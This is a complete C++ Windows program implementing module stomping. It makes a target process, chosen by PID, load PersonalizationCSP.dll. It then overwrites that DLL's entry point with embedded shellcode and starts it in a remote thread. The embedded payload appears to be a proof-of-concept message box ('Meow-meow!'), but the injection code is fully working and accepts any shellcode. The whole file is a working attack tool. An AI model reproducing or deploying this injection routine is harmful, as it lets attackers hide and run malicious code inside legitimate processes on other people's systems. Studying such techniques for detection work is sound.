#include <iostream>
#include <windows.h>
#include <psapi.h>
#include <string.h>

using namespace std;



int main () {

    const wchar_t load_dll[] = L"C:\\Windows\\System32\\PersonalizationCSP.dll";
    HMODULE module[1024] = {};
    DWORD lpcbNeeded = 0;
    SIZE_T modulesCount = 0;
    HMODULE remotemodule = NULL;
    CHAR load_dll_char[1024] = {};

    unsigned char shellcode[] =
    "\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xd0\x00\x00\x00\x41"
     "\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60"
     "\x3e\x48\x8b\x52\x18\x3e\x48\x8b\x52\x20\x3e\x48\x8b\x72"
     "\x50\x3e\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9\x48\x31\xc0\xac"
     "\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2"
     "\xed\x52\x41\x51\x3e\x48\x8b\x52\x20\x3e\x8b\x42\x3c\x48"
     "\x01\xd0\x3e\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x6f"
     "\x48\x01\xd0\x50\x3e\x8b\x48\x18\x3e\x44\x8b\x40\x20\x49"
     "\x01\xd0\xe3\x5c\x48\xff\xc9\x3e\x41\x8b\x34\x88\x48\x01"
     "\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01"
     "\xc1\x38\xe0\x75\xf1\x3e\x4c\x03\x4c\x24\x08\x45\x39\xd1"
     "\x75\xd6\x58\x3e\x44\x8b\x40\x24\x49\x01\xd0\x66\x3e\x41"
     "\x8b\x0c\x48\x3e\x44\x8b\x40\x1c\x49\x01\xd0\x3e\x41\x8b"
     "\x04\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58"
     "\x41\x59\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41"
     "\x59\x5a\x3e\x48\x8b\x12\xe9\x49\xff\xff\xff\x5d\x49\xc7"
     "\xc1\x00\x00\x00\x00\x3e\x48\x8d\x95\x1a\x01\x00\x00\x3e"
     "\x4c\x8d\x85\x25\x01\x00\x00\x48\x31\xc9\x41\xba\x45\x83"
     "\x56\x07\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd"
     "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
     "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
     "\xd5\x4d\x65\x6f\x77\x2d\x6d\x65\x6f\x77\x21\x00\x3d\x5e"
     "\x2e\x2e\x5e\x3d" ;

    size_t shellcodeSize = sizeof(shellcode) - 1 ;

    size_t dllsize = sizeof(load_dll);

    DWORD pid = 0;
    cout << "Enter PID of target process: " << endl;
    cin >> pid;

    HANDLE hprocess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hprocess) {
        cout << "OpenProcess failed. Error: " << GetLastError() << endl;
        return 1;
    }

    LPVOID remotebuffer = VirtualAllocEx(hprocess, NULL, dllsize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remotebuffer) {
        cout << "VirtualAllocEx failed. Error: " << GetLastError() << endl;
        CloseHandle(hprocess);
        return 1;
    }

    BOOL writemem = WriteProcessMemory(hprocess, remotebuffer, load_dll, dllsize, NULL);
    if (!writemem) {
        cout << "WriteProcessMemory failed. Error: " << GetLastError() << endl;
        CloseHandle(hprocess);
        return 1;
    }

    PTHREAD_START_ROUTINE Loadlibrary = (PTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW"); // we have used this to get the address of LoadLibrary function from kernel32.dll
    if (!Loadlibrary) {                                      
    cout << "GetProcAddress failed. Error: " << GetLastError() << endl;
    return 1;
    }

    HANDLE dllthread = CreateRemoteThread(hprocess, NULL, 0, Loadlibrary, remotebuffer, 0, NULL); // we have used this to create a remote thread in target process which will call LoadLibrary function and load our dll into target process
    if (!dllthread) {
        cout << "CreateRemoteThread failed. Error: " << GetLastError() << endl;
        return 1;
    }

    WaitForSingleObject(dllthread, 5000);

    BOOL process_enum = EnumProcessModules(hprocess, module, sizeof(module), &lpcbNeeded);
    if (!process_enum) {
        cout << "EnumProcessModules failed. Error: " << GetLastError() << endl;
        return 1;
    }

    modulesCount = lpcbNeeded / sizeof(HMODULE);
    cout << "Modules loaded in target process: " << modulesCount << endl;    

    for (SIZE_T i = 0; i < modulesCount; i++) {
    
    remotemodule = module[i];
    GetModuleBaseNameA(hprocess, remotemodule, load_dll_char, sizeof(load_dll_char));
    if (_stricmp(load_dll_char, "PersonalizationCSP.dll") == 0) {
        cout << "Found PersonalizationCSP.dll in target process." << remotemodule <<endl;
        break;
    }
    }

    DWORD headerBufferSize = 0x1000;
    LPVOID targetProcessHeaderBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, headerBufferSize);

    ReadProcessMemory(hprocess, remotemodule, targetProcessHeaderBuffer, headerBufferSize, NULL);
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)targetProcessHeaderBuffer;
	PIMAGE_NT_HEADERS ntHeader = (PIMAGE_NT_HEADERS)((DWORD_PTR)targetProcessHeaderBuffer + dosHeader->e_lfanew);

    LPVOID dllEntryPoint = (LPVOID)((DWORD_PTR)remotemodule + ntHeader->OptionalHeader.AddressOfEntryPoint);
    cout << "Entry Point of dll is : "  << dllEntryPoint << endl;

    DWORD oldProtect = 0;
    VirtualProtectEx(hprocess, dllEntryPoint, shellcodeSize, PAGE_EXECUTE_READWRITE, &oldProtect);

    WriteProcessMemory(hprocess, dllEntryPoint, shellcode, shellcodeSize, NULL);

    VirtualProtectEx(hprocess, dllEntryPoint, shellcodeSize, oldProtect, &oldProtect);

    CreateRemoteThread(hprocess, NULL, 0, (LPTHREAD_START_ROUTINE)dllEntryPoint, NULL, 0, NULL);

    return 0;

}